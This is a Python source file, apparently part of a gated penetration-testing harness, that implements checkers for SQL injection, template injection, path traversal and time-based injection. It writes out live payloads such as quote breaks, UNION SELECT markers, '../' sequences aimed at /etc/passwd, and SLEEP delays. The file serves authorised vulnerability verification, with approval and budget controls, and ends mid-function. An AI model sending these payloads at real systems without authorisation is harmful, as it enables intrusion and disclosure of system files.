"""Code-decided vulnerability checkers.

Every checker uses the HTTP tool safety path (scope, deny rules, budget, pacing,
approval and traffic logging) and follows one shape:

1. Send a normal request.
2. Send an attack request with random values made by the harness, not the model.
3. Send a near-identical control that should not work.
4. Repeat the sequence for at least two rounds.
5. Answer confirmed, not_confirmed or unclear from recorded answers only.

The harness turns each result into engine proof evidence tied to the recorded
request ids. Unclear is never treated as safe, and only a confirmed result can
prove a finding.
"""

from __future__ import annotations

import functools
import hashlib
import html
import json
import re
import secrets
import time
import urllib.parse
from collections.abc import Callable
from dataclasses import dataclass
from difflib import SequenceMatcher
from typing import Any

from kaiken.errors import HarnessError
from kaiken.gates import is_approved
from kaiken.jsroutes import is_app_shell
from kaiken.scope import READ_ONLY_METHODS
from kaiken.tools import (
    HTTP_METHODS,
    HttpOutcome,
    ToolOptions,
    _budget_limit,
    _http_exchange,
    absolute_url,
    require_test_approval,
)

VERDICTS = ("confirmed", "not_confirmed", "unclear")
CHECKER_NAMES = (
    "sqli",
    "ssti",
    "path_traversal",
    "timing",
    "open_redirect",
    "path_bypass",
    "callback",
)
MIN_ROUNDS = 2
MAX_ROUNDS = 5
MAX_BODY_FOR_HASH = 500_000
PLACEHOLDER = "\u00a7"

_SQL_ERROR_RE = re.compile(
    r"(?:you have an error in your sql|sql syntax|mysql_fetch|mysqli?_|"
    r"sqlite3?\.(?:operational|programming)error|sqlite_error|"
    r"unrecognized token: ?(?:\\*\"|&quot;|&#34;)|"
    r"near \"[^\"]{1,40}\": syntax error|ora-\d{5}|postgresql.{0,40}error|pg_query|psql:|"
    r"sqlstate\[|pdoexception|doctrine\\\\?dbal|"
    r"unclosed quotation mark (?:after|before) the character string|"
    r"quoted string not properly terminated|syntax error at or near|"
    r"invalid input syntax for|microsoft ole db|warning:\s*mysql|"
    r"sql command not properly ended|supplied argument is not a valid|"
    r"column count doesn't match value count|"
    r"the used select statements have a different number of columns|"
    r"unknown column|no such column|ambiguous column name)",
    re.IGNORECASE,
)


# A busy database also answers with SQL errors, but no input caused them.
_SQL_BUSY_RE = re.compile(
    r"database (?:table )?is locked|deadlock found|lock wait timeout|too many connections|"
    r"server has gone away",
    re.IGNORECASE,
)


class CheckerStopped(Exception):
    """Raised when the request or time budget runs out mid-check."""


@dataclass
class _Step:
    round: int
    purpose: str  # normal, attack or control
    label: str
    outcome: HttpOutcome

    @property
    def request_id(self) -> str:
        return self.outcome.request_id

    @property
    def status(self) -> int | None:
        return self.outcome.status

    @property
    def body(self) -> str:
        return self.outcome.body

    @property
    def headers(self) -> dict[str, str]:
        return self.outcome.headers

    @property
    def elapsed(self) -> float:
        return self.outcome.elapsed

    @property
    def error(self) -> str:
        return self.outcome.error


# ---- small shared helpers ---------------------------------------------------


def _query_param_value(url: str, param: str) -> str | None:
    query = urllib.parse.urlsplit(url).query
    for part in query.split("&"):
        if not part:
            continue
        key, _, raw = part.partition("=")
        if urllib.parse.unquote_plus(key) == param:
            return urllib.parse.unquote_plus(raw)
    return None


def _with_query_param(
    url: str, param: str, value: str, *, encoded: bool = False, safe: str = ""
) -> str:
    """Replace (or add) one query parameter, keeping every other part of the URL raw."""
    parts = urllib.parse.urlsplit(url)
    rendered = value if encoded else urllib.parse.quote(value, safe=safe)
    items = [part for part in parts.query.split("&") if part] if parts.query else []
    out: list[str] = []
    replaced = False
    for part in items:
        key = part.partition("=")[0]
        if urllib.parse.unquote_plus(key) == param and not replaced:
            out.append(f"{key}={rendered}")
            replaced = True
        else:
            out.append(part)
    if not replaced:
        out.append(f"{urllib.parse.quote(param, safe='')}={rendered}")
    return urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, "&".join(out), ""))


def _original_value(url: str, param: str, override: str) -> str:
    if isinstance(override, str) and override:
        return override
    found = _query_param_value(url, param)
    if found:
        return found
    return "1"


def _norm_text(text: str, tokens: list[str] | tuple[str, ...] = ()) -> str:
    """Normalise response text for comparison, without reflected payload noise."""
    value = html.unescape(text or "")
    replacements: set[str] = set()
    for token in tokens:
        if not token:
            continue
        replacements.add(token)
        replacements.add(urllib.parse.quote(token, safe=""))
        replacements.add(urllib.parse.quote_plus(token))
        replacements.add(html.escape(token, quote=True))
        replacements.add(html.escape(token, quote=False))
    for token in sorted(replacements, key=len, reverse=True):
        value = value.replace(token, PLACEHOLDER)
    return re.sub(r"\s+", " ", value).strip()


def _fingerprint(step: _Step, tokens: list[str] | tuple[str, ...] = ()) -> tuple[int | None, str]:
    body = (step.body or "")[:MAX_BODY_FOR_HASH]
    digest = hashlib.sha256(_norm_text(body, tokens).encode("utf-8")).hexdigest()[:16]
    return (step.status, digest)


def _usable_baseline(step: _Step) -> bool:
    return step.status is not None and 200 <= step.status < 400


def _answered(step: _Step) -> bool:
    return step.status is not None and step.status != 429


def _status_text(step: _Step) -> str:
    return str(step.status) if step.status is not None else "no answer"


# ---- base checker -----------------------------------------------------------


# purpose, label, URL, and what the answer must look like
_Probe = tuple[str, str, str, Callable[[_Step], bool]]
MAX_PROOF_STEPS = 80
REPEAT_PAIRS = 4
CHANGES_ON_ITS_OWN = (
    "the answers did not hold when the same tests were sent again in random order, so the page "
    "changes on its own"
)


class _Checker:
    name = ""
    default_identity = "operator"
    require_param = True
    has_body = False

    def __init__(
        self,
        harness: Any,
        options: ToolOptions,
        *,
        url: str,
        param: str = "",
        method: str = "GET",
        hypothesis_id: str = "",
        identity: str = "",
        cookie_jar: str = "",
        rounds: int = MIN_ROUNDS,
    ) -> None:
        self.harness = harness
        self.options = options if isinstance(options, ToolOptions) else ToolOptions()
        if not isinstance(url, str) or not url.strip():
            raise HarnessError("url is required")
        self.url = url.strip()
        self.param = param.strip() if isinstance(param, str) else ""
        if self.require_param and not self.param:
            raise HarnessError(f"{self.name} checker needs param: the query parameter to test")
        method_text = method.strip().upper() if isinstance(method, str) else ""
        if method_text not in HTTP_METHODS:
            raise HarnessError(
                f"unsupported HTTP method {method_text!r}. Use one of: {', '.join(HTTP_METHODS)}"
            )
        self.method = method_text
        self.hypothesis_id = hypothesis_id.strip() if isinstance(hypothesis_id, str) else ""
        chosen_identity = identity.strip() if isinstance(identity, str) and identity.strip() else ""
        self.identity = chosen_identity or self.default_identity
        if self.identity not in ("operator", "none", "custom"):
            raise HarnessError("identity must be one of: operator, none, custom")
        self.cookie_jar = cookie_jar.strip() if isinstance(cookie_jar, str) else ""
        if (
            isinstance(rounds, bool)
            or not isinstance(rounds, int)
            or not MIN_ROUNDS <= rounds <= MAX_ROUNDS
        ):
            raise HarnessError(f"rounds must be a whole number from {MIN_ROUNDS} to {MAX_ROUNDS}")
        self.rounds = rounds
        self.steps: list[_Step] = []
        self._preflight()

    # -- safety preflight -------------------------------------------------

    def planned_requests(self) -> int:
        return 3 * self.rounds

    def _preflight(self) -> None:
        case = self.harness.case()
        if case.get("status") == "closed":
            raise HarnessError("This case is closed. Start a new case with `kaiken new`.")
        if self.cookie_jar and self.identity == "none":
            raise HarnessError("refused: a cookie jar cannot be used with identity none")
        require_test_approval(
            self.harness,
            case,
            self.hypothesis_id,
            method=self.method,
            url=self._absolute(self.url),
            param=self.param,
            what="this check sends test input",
        )
        if (self.method not in READ_ONLY_METHODS or self.has_body) and not is_approved(
            case, "http-write"
        ):
            raise HarnessError(
                "refused: this checker sends a state-changing request and needs recorded "
                "http-write approval. Ask the user to run the approve command for http-write "
                "in their own terminal."
            )
        needed = self.planned_requests()
        limit = _budget_limit(case)
        usage = case.get("usage")
        used = int(usage.get("http_requests", 0) or 0) if isinstance(usage, dict) else 0
        if used + needed > limit:
            raise HarnessError(
                f"refused: {self.name} checker needs {needed} request(s) for {self.rounds} "
                f"round(s) but only {max(0, limit - used)} left in the request budget ({limit})"
            )

    # -- requests ---------------------------------------------------------

    def _send(
        self,
        round_index: int,
        purpose: str,
        label: str,
        url: str,
        *,
        method: str | None = None,
        body: str | None = None,
        headers: dict[str, str] | None = None,
    ) -> _Step:
        try:
            outcome = _http_exchange(
                self.harness,
                method=method or self.method,
                url=url,
                headers=headers,
                body=body,
                hypothesis_id=self.hypothesis_id,
                pacer=self.options.pacer,
                default_headers=self.options.default_headers,
                secret_header_names=self.options.secret_header_names,
                proxy=self.options.proxy,
                identity=self.identity,
                cookie_jar=self.cookie_jar,
                tls_cert=self.options.tls_cert,
                test_target=self._absolute(self.url),
            )
        except HarnessError as exc:
            message = str(exc)
            if "request budget reached" in message or "time budget reached" in message:
                raise CheckerStopped(message) from None
            raise
        step = _Step(round=round_index, purpose=purpose, label=label, outcome=outcome)
        self.steps.append(step)
        return step

    def _repeat_problem(self, probes: Callable[[], list[_Probe]], times: int) -> str:
        """Send fresh attacks and controls again in random order, or "" when all of them hold.

        The rounds always use the same order, so an app that changes on its own can match them by
        chance. It cannot keep matching here.
        """
        for _ in range(times):
            batch = probes()
            secrets.SystemRandom().shuffle(batch)
            for purpose, label, url, holds in batch:
                step = self._send(self.rounds, purpose, f"{label} repeat", url)
                if not _answered(step):
                    return "a repeat got no usable answer (network failure or rate limit)"
                if not holds(step):
                    return CHANGES_ON_ITS_OWN
        return ""

    def _absolute(self, url: str) -> str:
        return absolute_url(self.harness.case(), url)

    def _url_with(self, value: str, *, encoded: bool = False, safe: str = "") -> str:
        return _with_query_param(
            self._absolute(self.url), self.param, value, encoded=encoded, safe=safe
        )

    # -- verdict and proof -------------------------------------------------

    def evaluate(self) -> tuple[str, str, dict[str, Any], list[_Step] | None]:
        raise NotImplementedError

    def target_label(self) -> str:
        return f"{self.method} {self.url}"

    def _evidence_role(self, step: _Step, decisive_ids: set[int], verdict: str) -> str:
        if step.round == 0 and step.purpose == "normal":
            return "normal"
        if (
            verdict == "confirmed"
            and id(step) in decisive_ids
            and step.round == 0
            and step.purpose in ("attack", "control")
        ):
            return step.purpose
        return "repeat"

    def _finish(
        self,
        verdict: str,
        reason: str,
        details: dict[str, Any] | None,
        decisive: list[_Step] | None,
    ) -> dict[str, Any]:
        if verdict not in VERDICTS:
            verdict = "unclear"
        decisive_ids = {id(step) for step in (decisive or [])} if verdict == "confirmed" else set()
        steps_payload: list[dict[str, Any]] = []
        for step in self.steps:
            role = self._evidence_role(step, decisive_ids, verdict)
            summary = (
                f"{self.name} checker round {step.round + 1} {step.purpose} "
                f"({step.label}), status {_status_text(step)}"
            )
            steps_payload.append({"request_id": step.request_id, "role": role, "summary": summary})
        proof = self.harness.record_engine_proof(
            checker=self.name,
            verdict=verdict,
            reason=reason,
            target=self.target_label(),
            steps=steps_payload,
            hypothesis_id=self.hypothesis_id,
            rounds=self.rounds,
            details=details or {},
        )
        if verdict == "confirmed":
            note = (
                "Confirmed by code from recorded requests. Cite the proof_id and evidence_ids "
                "when proving the hypothesis; gates still apply."
            )
        elif verdict == "not_confirmed":
            note = "Not confirmed in the recorded rounds. This does not prove the target is safe."
        else:
            note = (
                "Unclear: the check could not decide. Unclear is never safe. Do not report this "
                "as confirmed or as proof that the target is safe."
            )
        return {
            "checker": self.name,
            "verdict": verdict,
            "proof_id": proof["proof_id"],
            "evidence_ids": proof["evidence_ids"],
            "rounds": self.rounds,
            "hypothesis_id": self.hypothesis_id,
            "reason": reason,
            "details": details or {},
            "requests": [
                {
                    "request_id": step.request_id,
                    "round": step.round + 1,
                    "purpose": step.purpose,
                    "label": step.label,
                    "status": step.outcome.status,
                    "elapsed_seconds": round(step.outcome.elapsed, 3),
                }
                for step in self.steps
            ],
            "note": note,
        }

    def execute(self) -> dict[str, Any]:
        try:
            verdict, reason, details, decisive = self.evaluate()
        except CheckerStopped as exc:
            return self._finish(
                "unclear",
                f"stopped before every round finished: {exc}",
                {"stopped": True},
                None,
            )
        return self._finish(verdict, reason, details or {}, decisive)


# ---- SQL injection ----------------------------------------------------------


def _has_sql_error(step: _Step) -> bool:
    body = step.body or ""
    return bool(_SQL_ERROR_RE.search(body)) and not _SQL_BUSY_RE.search(body)


class SQLiChecker(_Checker):
    """Error, boolean and UNION probes with random markers.

    The control is the UNION payload with every quote doubled. A database reads that as plain
    text, while a filter, a search page or an echo reacts to it like it reacts to the attack.
    """

    name = "sqli"

    def planned_requests(self) -> int:
        return 6 * self.rounds + 2 * REPEAT_PAIRS

    def _boolean_values(self, orig: str) -> tuple[str, str, list[str]]:
        """A true and a false condition of the same length, and their random parts."""
        marker, other = ("gq" + secrets.token_hex(6) for _ in range(2))
        true = f"{orig}' AND '{marker}'='{marker}'-- "
        false = f"{orig}' AND '{marker}'='{other}'-- "
        # The value itself is masked too, because it is masked in the page it is compared with.
        return true, false, [true, false, marker, other, orig]

    @staticmethod
    def _doubled_quotes(orig: str) -> tuple[str, str]:
        """The harmless twin of the UNION payload, and the marker it must not produce."""
        marker = "gq" + secrets.token_hex(6)
        return f"{orig}'' UNION SELECT ''{marker[:7]}''||''{marker[7:]}''-- ", marker

    @staticmethod
    def _union_value(orig: str) -> tuple[str, str]:
        marker = "gq" + secrets.token_hex(6)
        return f"{orig}' UNION SELECT '{marker[:7]}'||'{marker[7:]}'-- ", marker

    def _repeat_probes(self, technique: str, orig: str, normal: _Step) -> list[_Probe]:
        if technique == "boolean":
            true, false, tokens = self._boolean_values(orig)
            wanted = _fingerprint(normal, [orig])
            return [
                (
                    "attack",
                    "boolean true",
                    self._url_with(true),
                    lambda step: _fingerprint(step, tokens) == wanted,
                ),
                (
                    "control",
                    "boolean false",
                    self._url_with(false),
                    lambda step: _fingerprint(step, tokens) != wanted,
                ),
            ]
        plain, quoted = self._doubled_quotes(orig)
        if technique == "error":
            attack: _Probe = (
                "attack",
                "error quote",
                self._url_with(orig + "'"),
                _has_sql_error,
            )
        else:
            union, marker = self._union_value(orig)
            attack = (
                "attack",
                "union marker",
                self._url_with(union),
                lambda step: marker in (step.body or ""),
            )
        return [
            attack,
            (
                "control",
                "doubled quotes",
                self._url_with(plain),
                lambda step: (
                    not _SQL_ERROR_RE.search(step.body or "") and quoted not in (step.body or "")
                ),
            ),
        ]

    def evaluate(self) -> tuple[str, str, dict[str, Any], list[_Step] | None]:
        orig = _original_value(self.url, self.param, self.value)
        rounds: list[dict[str, Any]] = []
        steps_by_round: list[dict[str, _Step]] = []
        unclear_baseline = ""
        for r in range(self.rounds):
            error_payload = orig + "'"
            plain_payload, quoted = self._doubled_quotes(orig)
            bool_true, bool_false, bool_tokens = self._boolean_values(orig)
            union_payload, marker = self._union_value(orig)

            normal = self._send(r, "normal", "baseline", self._url_with(orig))
            error = self._send(r, "attack", "error quote", self._url_with(error_payload))
            plain = self._send(r, "control", "doubled quotes", self._url_with(plain_payload))
            btrue = self._send(r, "attack", "boolean true", self._url_with(bool_true))
            bfalse = self._send(r, "control", "boolean false", self._url_with(bool_false))
            union = self._send(r, "attack", "union marker", self._url_with(union_payload))

            if not _usable_baseline(normal):
                unclear_baseline = (
                    f"baseline request got status {_status_text(normal)}; cannot compare answers"
                )
            any_no_answer = any(
                not _answered(item) for item in (normal, error, plain, btrue, bfalse, union)
            )
            if any_no_answer:
                unclear_baseline = "a request got no usable answer (network failure or rate limit)"

            error_ok = bool(
                _answered(error)
                and _has_sql_error(error)
                and not _SQL_ERROR_RE.search(normal.body or "")
                and not _SQL_ERROR_RE.search(plain.body or "")
            )
            f_normal = _fingerprint(normal, [orig])
            f_true = _fingerprint(btrue, bool_tokens)
            f_false = _fingerprint(bfalse, bool_tokens)
            boolean_ok = bool(
                _answered(btrue)
                and _answered(bfalse)
                and f_true == f_normal
                and f_false != f_normal
                and f_true != f_false
                # A database finds no row for the doubled quotes either.
                and _fingerprint(plain, [plain_payload, quoted, orig]) != f_normal
            )
            union_ok = bool(
                _answered(union)
                and union.status is not None
                and 200 <= union.status < 500
                and marker in (union.body or "")
                and marker not in (normal.body or "")
                and marker not in (plain.body or "")
                and quoted not in (plain.body or "")
            )
            rounds.append(
                {
                    "round": r + 1,
                    "error": error_ok,
                    "boolean": boolean_ok,
                    "union": union_ok,
                    "baseline_status": normal.status,
                }
            )
            steps_by_round.append(
                {
                    "normal": normal,
                    "error": error,
                    "plain": plain,
                    "btrue": btrue,
                    "bfalse": bfalse,
                    "union": union,
                }
            )
        details: dict[str, Any] = {"rounds": rounds}
        if unclear_baseline:
            return "unclear", unclear_baseline, details, None
        for technique, label in (
            ("error", "error-based"),
            ("boolean", "boolean-based"),
            ("union", "UNION-based"),
        ):
            flags = [bool(item[technique]) for item in rounds]
            if all(flags):
                baseline = steps_by_round[-1]["normal"]
                problem = self._repeat_problem(
                    functools.partial(self._repeat_probes, technique, orig, baseline), REPEAT_PAIRS
                )
                if problem:
                    return "unclear", f"{label} SQL injection: {problem}", details, None
                decisive: list[_Step] = []
                for steps in steps_by_round:
                    if technique == "error":
                        chosen = [steps["normal"], steps["error"], steps["plain"]]
                    elif technique == "boolean":
                        chosen = [steps["normal"], steps["btrue"], steps["bfalse"]]
                    else:
                        chosen = [steps["normal"], steps["union"], steps["plain"]]
                    decisive.extend(chosen)
                return (
                    "confirmed",
                    f"{label} SQL injection confirmed across {self.rounds} rounds with controls",
                    details,
                    decisive,
                )
            if any(flags):
                return (
                    "unclear",
                    (
                        f"{label} SQL injection difference appeared in some rounds but not all; "
                        "repeats did not agree"
                    ),
                    details,
                    None,
                )
        return (
            "not_confirmed",
            f"no SQL error, boolean difference or UNION marker reproduced in {self.rounds} rounds",
            details,
            None,
        )

    def __init__(
        self, harness: Any, options: ToolOptions, *, value: str = "", **kwargs: Any
    ) -> None:
        self.value = value.strip() if isinstance(value, str) else ""
        super().__init__(harness, options, **kwargs)


# ---- template injection -----------------------------------------------------


SSTI_FORMS: tuple[tuple[str, str], ...] = (
    ("curly", "{{%d*%d}}"),
    ("dollar", "${%d*%d}"),
    ("erb", "<%%= %d*%d %%>"),
    ("hash", "#{%d*%d}"),
)


DECOY_PRODUCTS = 64


def _random_factors() -> tuple[int, int]:
    return 100 + secrets.randbelow(900), 100 + secrets.randbelow(900)


def _holds_any_number(body: str, product: int) -> bool:
    """True when the page also holds products that were never sent, so a match means nothing."""
    decoys = {a * b for a, b in (_random_factors() for _ in range(DECOY_PRODUCTS))} - {product}
    rest = body.replace(str(product), " ")
    return any(str(decoy) in rest for decoy in decoys)


class SSTIChecker(_Checker):
    """Two harness-made numbers per round; the product must appear only in the attack answer."""

    name = "ssti"

    def planned_requests(self) -> int:
        return 3 * self.rounds * len(SSTI_FORMS)

    def evaluate(self) -> tuple[str, str, dict[str, Any], list[_Step] | None]:
        orig = _original_value(self.url, self.param, self.value)
        details: dict[str, Any] = {"forms": {}}
        first_unclear = ""
        for form_name, template in SSTI_FORMS:
            passes: list[bool] = []
            trios: list[tuple[_Step, _Step, _Step]] = []
            form_unclear = ""
            for r in range(self.rounds):
                a, b = _random_factors()
                product = a * b
                expression = template % (a, b)
                plain_text = f"{a}*{b}"
                normal = self._send(r, "normal", f"{form_name} baseline", self._url_with(orig))
                attack = self._send(
                    r, "attack", f"{form_name} expression", self._url_with(expression)
                )
                control = self._send(
                    r, "control", f"{form_name} plain text", self._url_with(plain_text)
                )
                trios.append((normal, attack, control))
                if not _usable_baseline(normal):
                    form_unclear = (
                        f"{form_name} form baseline got status {_status_text(normal)}; "
                        "cannot compare answers"
                    )
                elif not _answered(attack) or not _answered(control):
                    form_unclear = (
                        f"{form_name} form attack or control got no usable answer "
                        "(network failure or rate limit)"
                    )
                else:
                    evaluated = (
                        attack.status is not None
                        and 200 <= attack.status < 400
                        and str(product) in (attack.body or "")
                        and str(product) not in (normal.body or "")
                        and str(product) not in (control.body or "")
                    )
                    if evaluated and _holds_any_number(attack.body or "", product):
                        form_unclear = (
                            f"{form_name} form answer also holds numbers the check never sent, so "
                            "the expected product may be there by chance"
                        )
                    passes.append(evaluated)
            details["forms"][form_name] = {"rounds": passes}
            if form_unclear:
                first_unclear = first_unclear or form_unclear
                continue
            if all(passes):
                decisive = [step for trio in trios for step in trio]
                return (
                    "confirmed",
                    (
                        f"template injection ({form_name} form) confirmed: the product of two "
                        f"harness numbers appeared only in attack answers across {self.rounds} rounds"
                    ),
                    details,
                    decisive,
                )
            if any(passes):
                first_unclear = (
                    f"{form_name} form evaluated in some rounds but not all; repeats did not agree"
                )
        if first_unclear:
            return "unclear", first_unclear, details, None
        return (
            "not_confirmed",
            (
                f"no template arithmetic form evaluated across {self.rounds} rounds "
                f"({len(SSTI_FORMS)} forms tested with plain-text controls)"
            ),
            details,
            None,
        )

    def __init__(
        self, harness: Any, options: ToolOptions, *, value: str = "", **kwargs: Any
    ) -> None:
        self.value = value.strip() if isinstance(value, str) else ""
        super().__init__(harness, options, **kwargs)


# ---- path traversal ---------------------------------------------------------


_DEFAULT_PASSWD_SIGNATURE = r"root:[^:\r\n]*:0:0:"
TRAVERSAL_DEPTH = 8


class PathTraversalChecker(_Checker):
    """Raw and percent-encoded traversal to a real file.

    The control asks for a missing file whose path starts with the real one, so a page that only
    searches for, explains or echoes the path gives both the same answer.
    """

    name = "path_traversal"

    def __init__(
        self,
        harness: Any,
        options: ToolOptions,
        *,
        value: str = "",
        file_path: str = "/etc/passwd",
        file_signature: str = "",
        **kwargs: Any,
    ) -> None:
        self.value = value.strip() if isinstance(value, str) else ""
        path_text = file_path.strip() if isinstance(file_path, str) else ""
        if not path_text.startswith("/") or len(path_text) < 2 or len(path_text) > 200:
            raise HarnessError("file_path must be an absolute file path such as /etc/passwd")
        self.file_path = path_text
        signature_text = file_signature.strip() if isinstance(file_signature, str) else ""
        if not signature_text:
            if self.file_path != "/etc/passwd":
                raise HarnessError(
                    "file_signature is required when file_path is not /etc/passwd. "
                    "Pass a short regular expression that matches the file content."
                )
            signature_text = _DEFAULT_PASSWD_SIGNATURE
        try:
            self.file_pattern = re.compile(signature_text)
        except re.error as exc:
            raise HarnessError(f"file_signature is not a valid regular expression: {exc}") from None
        if any(self.file_pattern.search(text) for text in ("", *self._payloads())):
            raise HarnessError(
                "file_signature also matches an empty page or the payload itself. Use text that "
                "only the content of the file has."
            )
        super().__init__(harness, options, **kwargs)

    def _payloads(self) -> tuple[str, str]:
        """The raw and the percent-encoded path of the file."""
        relative = self.file_path.lstrip("/")
        return (
            "../" * TRAVERSAL_DEPTH + relative,
            "%2e%2e%2f" * TRAVERSAL_DEPTH + urllib.parse.quote(relative, safe=""),
        )

    def planned_requests(self) -> int:
        return 4 * self.rounds + 2 * REPEAT_PAIRS

    def _missing_value(self) -> str:
        return f"{self._payloads()[0]}.gq-missing-{secrets.token_hex(4)}"

    def _repeat_probes(self, variant: str) -> list[_Probe]:
        def shows_file(step: _Step) -> bool:
            return bool(self.file_pattern.search(step.body or ""))

        payload = self._payloads()[0 if variant == "raw" else 1]
        return [
            (
                "attack",
                f"{variant} traversal",
                self._url_with(payload, encoded=True),
                shows_file,
            ),
            (
                "control",
                "missing file",
                self._url_with(self._missing_value(), encoded=True),
                lambda step: not shows_file(step),
            ),
        ]

    def evaluate(self) -> tuple[str, str, dict[str, Any], list[_Step] | None]:
        orig = _original_value(self.url, self.param, self.value)
        raw_existing, encoded_existing = self._payloads()
        details: dict[str, Any] = {"file_path": self.file_path, "rounds": []}
        flags: dict[str, list[bool]] = {"raw": [], "encoded": []}
        trios: dict[str, list[tuple[_Step, _Step, _Step]]] = {"raw": [], "encoded": []}
        unclear = ""
        for r in range(self.rounds):
            missing_value = self._missing_value()
            normal = self._send(r, "normal", "baseline file", self._url_with(orig))
            attack_raw = self._send(
                r, "attack", "raw traversal", self._url_with(raw_existing, encoded=True)
            )
            attack_encoded = self._send(
                r, "attack", "encoded traversal", self._url_with(encoded_existing, encoded=True)
            )
            missing = self._send(
                r, "control", "missing file control", self._url_with(missing_value, encoded=True)
            )
            round_info: dict[str, Any] = {
                "round": r + 1,
                "baseline_status": normal.status,
                "missing_status": missing.status,
            }
            if not _usable_baseline(normal):
                unclear = (
                    f"baseline request got status {_status_text(normal)}; cannot compare answers"
                )
            elif (
                not _answered(missing) or not _answered(attack_raw) or not _answered(attack_encoded)
            ):
                unclear = "a request got no usable answer (network failure or rate limit)"
            missing_has_signature = bool(self.file_pattern.search(missing.body or ""))
            normal_has_signature = bool(self.file_pattern.search(normal.body or ""))
            for variant, attack in (("raw", attack_raw), ("encoded", attack_encoded)):
                has_signature = bool(self.file_pattern.search(attack.body or ""))
                tokens_existing = [raw_existing, encoded_existing, missing_value]
                differs = _fingerprint(attack, tokens_existing) != _fingerprint(
                    missing, tokens_existing
                )
                ok = bool(
                    _answered(attack)
                    and has_signature
                    and not normal_has_signature
                    and not missing_has_signature
                    and differs
                )
                flags[variant].append(ok)
                trios[variant].append((normal, attack, missing))
                round_info[variant] = {
                    "signature": has_signature,
                    "missing_signature": missing_has_signature,
                    "differs_from_missing": differs,
                }
            details["rounds"].append(round_info)
        if unclear:
            return "unclear", unclear, details, None
        for variant in ("raw", "encoded"):
            results = flags[variant]
            if all(results):
                problem = self._repeat_problem(
                    functools.partial(self._repeat_probes, variant), REPEAT_PAIRS
                )
                if problem:
                    return (
                        "unclear",
                        f"path traversal ({variant} payload): {problem}",
                        details,
                        None,
                    )
                decisive = [step for trio in trios[variant] for step in trio]
                return (
                    "confirmed",
                    (
                        f"path traversal ({variant} payload) confirmed: the real file signature "
                        f"appeared only in attack answers and differed from the missing-file "
                        f"control across {self.rounds} rounds"
                    ),
                    details,
                    decisive,
                )
            if any(results):
                return (
                    "unclear",
                    (
                        f"path traversal ({variant} payload) worked in some rounds but not all; "
                        "repeats did not agree"
                    ),
                    details,
                    None,
                )
        return (
            "not_confirmed",
            (
                f"no traversal payload returned the real file signature in place of the "
                f"missing-file control across {self.rounds} rounds"
            ),
            details,
            None,
        )


# ---- timing -----------------------------------------------------------------


DEFAULT_TIMING_TEMPLATE = "{orig}' AND SLEEP({delay})-- "
MIN_TIMING_DELAY = 0.5
MAX_TIMING_DELAY = 5.0


class TimingChecker(_Checker):
    """Delayed attack and zero-delay control. The pause must grow with the requested delay."""

    name = "timing"

    def __init__(
        self,
        harness: Any,
        options: ToolOptions,
        *,
        value: str = "",
        template: str = "",
        delay: float = 2.0,
        margin: float | None = None,
        **kwargs: Any,
    ) -> None:
        self.value = value.strip() if isinstance(value, str) else ""
        template_text = template if isinstance(template, str) and template.strip() else ""
        if not template_text:
            template_text = DEFAULT_TIMING_TEMPLATE
        if "{delay}" not in template_text:
            raise HarnessError(
                "timing template must contain {delay} so the control can use a zero delay"
            )
        if len(template_text) > 300:
            raise HarnessError("timing template must be at most 300 characters")
        self.template = template_text
        if isinstance(delay, bool) or not isinstance(delay, (int, float)):
            raise HarnessError(
                f"delay must be a number from {MIN_TIMING_DELAY} to {MAX_TIMING_DELAY} seconds"
            )
        delay_value = float(delay)
        if not MIN_TIMING_DELAY <= delay_value <= MAX_TIMING_DELAY:
            raise HarnessError(
                f"delay must be a number from {MIN_TIMING_DELAY} to {MAX_TIMING_DELAY} seconds"
            )
        self.delay = delay_value
        if margin is None:
            margin_value = max(0.3, delay_value * 0.4)
        else:
            if isinstance(margin, bool) or not isinstance(margin, (int, float)):
                raise HarnessError("margin must be a number of seconds")
            margin_value = float(margin)
            if not 0.05 <= margin_value < delay_value:
                raise HarnessError("margin must be at least 0.05 seconds and smaller than delay")
        self.margin = margin_value
        # Every second round asks for another delay. A pause that stays the same is not the payload.
        longer = delay_value * 2
        self.second_delay = longer if longer <= MAX_TIMING_DELAY else delay_value / 2
        super().__init__(harness, options, **kwargs)

    def planned_requests(self) -> int:
        return 3 * self.rounds + 4

    def _render(self, orig: str, delay_text: str) -> str:
        return self.template.replace("{orig}", orig).replace("{delay}", delay_text)

    def _timing_repeat_problem(self, orig: str, trios: list[tuple[_Step, _Step, _Step]]) -> str:
        """Ask for both delays once more, each next to a zero delay, in random order.

        Then every delayed answer must follow its delay against every answer without one.
        """
        fast = [step.elapsed for trio in trios for step in (trio[0], trio[2])]
        slow: dict[float, list[float]] = {self.delay: [], self.second_delay: []}
        for index, (_normal, attack, _control) in enumerate(trios):
            slow[self.second_delay if index % 2 else self.delay].append(attack.elapsed)

        def keep(times: list[float]) -> Callable[[_Step], bool]:
            def store(step: _Step) -> bool:
                times.append(step.elapsed)
                return True

            return store

        def probes() -> list[_Probe]:
            zero = self._url_with(self._render(orig, "0"))
            batch: list[_Probe] = []
            for delay, times in slow.items():
                delayed = self._url_with(self._render(orig, f"{delay:g}"))
                batch.append(("attack", "delayed payload", delayed, keep(times)))
                batch.append(("control", "zero-delay control", zero, keep(fast)))
            return batch

        problem = self._repeat_problem(probes, 1)
        if problem:
            return problem
        short, long = sorted(slow)
        for delay, times in slow.items():
            margin = self.margin * delay / self.delay
            if min(times) - max(fast) < margin:
                return CHANGES_ON_ITS_OWN
            if max(times) - min(fast) > delay + max(0.75, delay * 0.6):
                return CHANGES_ON_ITS_OWN
        if min(slow[long]) - max(slow[short]) < (long - short) / 2:
            return CHANGES_ON_ITS_OWN
        return ""

    def evaluate(self) -> tuple[str, str, dict[str, Any], list[_Step] | None]:
        orig = _original_value(self.url, self.param, self.value)
        control_value = self._render(orig, "0")
        details: dict[str, Any] = {
            "delay_seconds": self.delay,
            "second_delay_seconds": self.second_delay,
            "margin_seconds": self.margin,
            "rounds": [],
        }
        extra_seconds: dict[float, list[float]] = {self.delay: [], self.second_delay: []}
        passes: list[bool] = []
        slower: list[bool] = []
        trios: list[tuple[_Step, _Step, _Step]] = []
        unclear = ""
        for r in range(self.rounds):
            delay = self.second_delay if r % 2 else self.delay
            margin = self.margin * delay / self.delay
            attack_value = self._render(orig, f"{delay:g}")
            normal = self._send(r, "normal", "baseline", self._url_with(orig))
            attack = self._send(r, "attack", "delayed payload", self._url_with(attack_value))
            control = self._send(r, "control", "zero-delay control", self._url_with(control_value))
            trios.append((normal, attack, control))
            if not _answered(normal) or not _answered(attack) or not _answered(control):
